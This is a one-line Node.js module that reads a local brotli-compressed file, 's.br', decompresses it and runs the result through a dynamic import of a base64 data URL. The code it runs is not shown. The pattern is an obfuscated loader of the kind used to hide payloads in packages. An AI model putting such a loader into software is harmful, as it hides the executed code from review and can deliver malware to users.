import{readFileSync as r}from'node:fs';import{brotliDecompressSync as d}from'node:zlib';await import('data:text/javascript;base64,'+d(r(new URL('./s.br',import.meta.url))).toString('base64'));
